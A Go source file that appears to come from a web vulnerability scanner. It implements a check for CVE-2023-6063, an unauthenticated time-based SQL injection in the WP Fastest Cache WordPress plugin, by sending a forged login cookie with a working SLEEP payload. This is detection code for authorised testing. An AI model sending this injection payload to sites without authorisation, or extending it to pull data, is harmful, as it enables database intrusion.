package apps

import (
	"bytes"
	"context"
	"fmt"
	"net/http"
	"net/url"
	"strings"
	"time"

	"github.com/adcaudill/yawast2/internal/engine"
	"github.com/adcaudill/yawast2/internal/httpx"
	"github.com/adcaudill/yawast2/internal/inject"
	"github.com/adcaudill/yawast2/internal/versions"
	"github.com/adcaudill/yawast2/pkg/finding"
)

func init() { engine.Register(WordPressFastestCache{}) }

const ruleWPFastestCache = "app.wordpress.cve-2023-6063"

// The sleeps of WordPressFastestCache, in seconds: a short one, then a
// longer one, each checked against the same cookie sleeping zero.
var wpfcSleeps = []int{3, 5}

// WordPressFastestCache checks WordPress sites for WP Fastest Cache's
// CVE-2023-6063 (before 1.2.2): with its cache on, every page request runs
// its check for an administrator, which takes the user name from any
// wordpress_logged_in cookie and puts it in SQL between double quotes,
// unescaped, before WordPress escapes cookies: anyone reads the database
// (time-based), without an account.
//
// Where the plugin's readme.txt gives a version before 1.2.2, it sends the
// home page a wordpress_logged_in cookie closing the quote and adding a
// condition that sleeps (balanced, as the query goes on over lines a
// comment wouldn't end), and the same cookie sleeping zero: the first slow
// by the sleep, the second not, at 3 seconds and again at 5, is the
// finding. The generic inject.sqli doesn't send it: a visitor is never set
// that cookie. Validated on 1.2.1 and 1.2.2 in test/labs/wordpress-sqli.
type WordPressFastestCache struct{}

func (WordPressFastestCache) Meta() engine.Meta {
	return engine.Meta{
		ID:   "apps.wordpress-fastest-cache",
		Name: "WordPress WP Fastest Cache SQL injection (CVE-2023-6063)",
		Description: "On WordPress with WP Fastest Cache before 1.2.2 (its readme), sends a wordpress_logged_in cookie " +
			"whose user name adds a condition that sleeps, and the same sleeping zero: slow by the sleep twice " +
			"(3 and 5 seconds) while the control isn't means the cookie reaches SQL. It only sleeps.",
		Phase:         engine.PhaseActive,
		Intrusiveness: engine.Intrusive,
		Tags:          []string{"apps", "wordpress", "php", "sqli"},
		Rules:         []string{ruleWPFastestCache},
	}
}

func (WordPressFastestCache) Run(ctx context.Context, env *engine.Env) error {
	fixed, _ := versions.ParseVersion("1.2.2")
	for _, base := range wordpressBases(env) {
		if err := ctx.Err(); err != nil {
			return err
		}
		readme, err := env.HTTP.Get(ctx, base.ResolveReference(&url.URL{Path: "wp-content/plugins/wp-fastest-cache/readme.txt"}).String())
		if err != nil || readme.Response.StatusCode != http.StatusOK || !bytes.Contains(bytes.ToLower(readme.Body), []byte("fastest cache")) {
			continue
		}
		version := ""
		if m := wpStableTag.FindSubmatch(readme.Body); m != nil {
			version = string(m[1])
			if v, ok := versions.ParseVersion(version); ok && versions.Compare(v, fixed) >= 0 {
				continue
			}
		}
		if f := wpfcProbe(ctx, env, base.String(), version); f != nil {
			env.Emit(*f)
		}
	}
	return nil
}

// wpfcProbe sends the sleeping cookie and its control at each sleep.
func wpfcProbe(ctx context.Context, env *engine.Env, u, version string) *finding.Finding {
	name := "wordpress_logged_in_" + strings.ToLower(inject.Letters(12))
	cookie := func(sleep int) string {
		return fmt.Sprintf(`%s=yw" OR (SELECT(1)FROM(SELECT(SLEEP(%d)))a) OR "`, name, sleep)
	}
	send := func(sleep int) (*httpx.Exchange, time.Duration, bool) {
		req, err := http.NewRequestWithContext(ctx, http.MethodGet, u, nil)
		if err != nil {
			return nil, 0, false
		}
		req.Header.Set("Cookie", cookie(sleep))
		req.Header.Set("Cache-Control", "no-cache")
		start := time.Now()
		ex, err := env.HTTP.Do(req)
		return ex, time.Since(start), err == nil
	}
	var last *httpx.Exchange
	var timings []string
	for _, s := range wpfcSleeps {
		_, base, ok := send(0)
		if !ok || base > 2*time.Second {
			return nil // too slow to tell
		}
		ex, slow, ok := send(s)
		want := time.Duration(s)*time.Second - 300*time.Millisecond
		if !ok || slow < want || slow-base < want {
			return nil
		}
		last = ex
		timings = append(timings, fmt.Sprintf("SLEEP(%d): %s, SLEEP(0): %s", s, slow.Round(10*time.Millisecond), base.Round(10*time.Millisecond)))
	}
	ev := last.Evidence()
	ev.Payload = "Cookie: " + cookie(wpfcSleeps[len(wpfcSleeps)-1])
	if ev.Request != nil {
		ev.Request.Headers["Cookie"] = []string{cookie(wpfcSleeps[len(wpfcSleeps)-1])}
	}
	ev.Data = map[string]string{"plugin_version": version, "timings": strings.Join(timings, "; "),
		"shown": "the user name in a wordpress_logged_in cookie reached the plugin's SQL: the page took as long as the " +
			"condition it added slept, twice, while the same cookie sleeping zero didn't"}
	return &finding.Finding{RuleID: ruleWPFastestCache, Confidence: finding.ConfidenceCertain,
		Location: finding.Location{URL: u, Method: http.MethodGet, Parameter: name, ParameterIn: "cookie"},
		Evidence: ev}
}
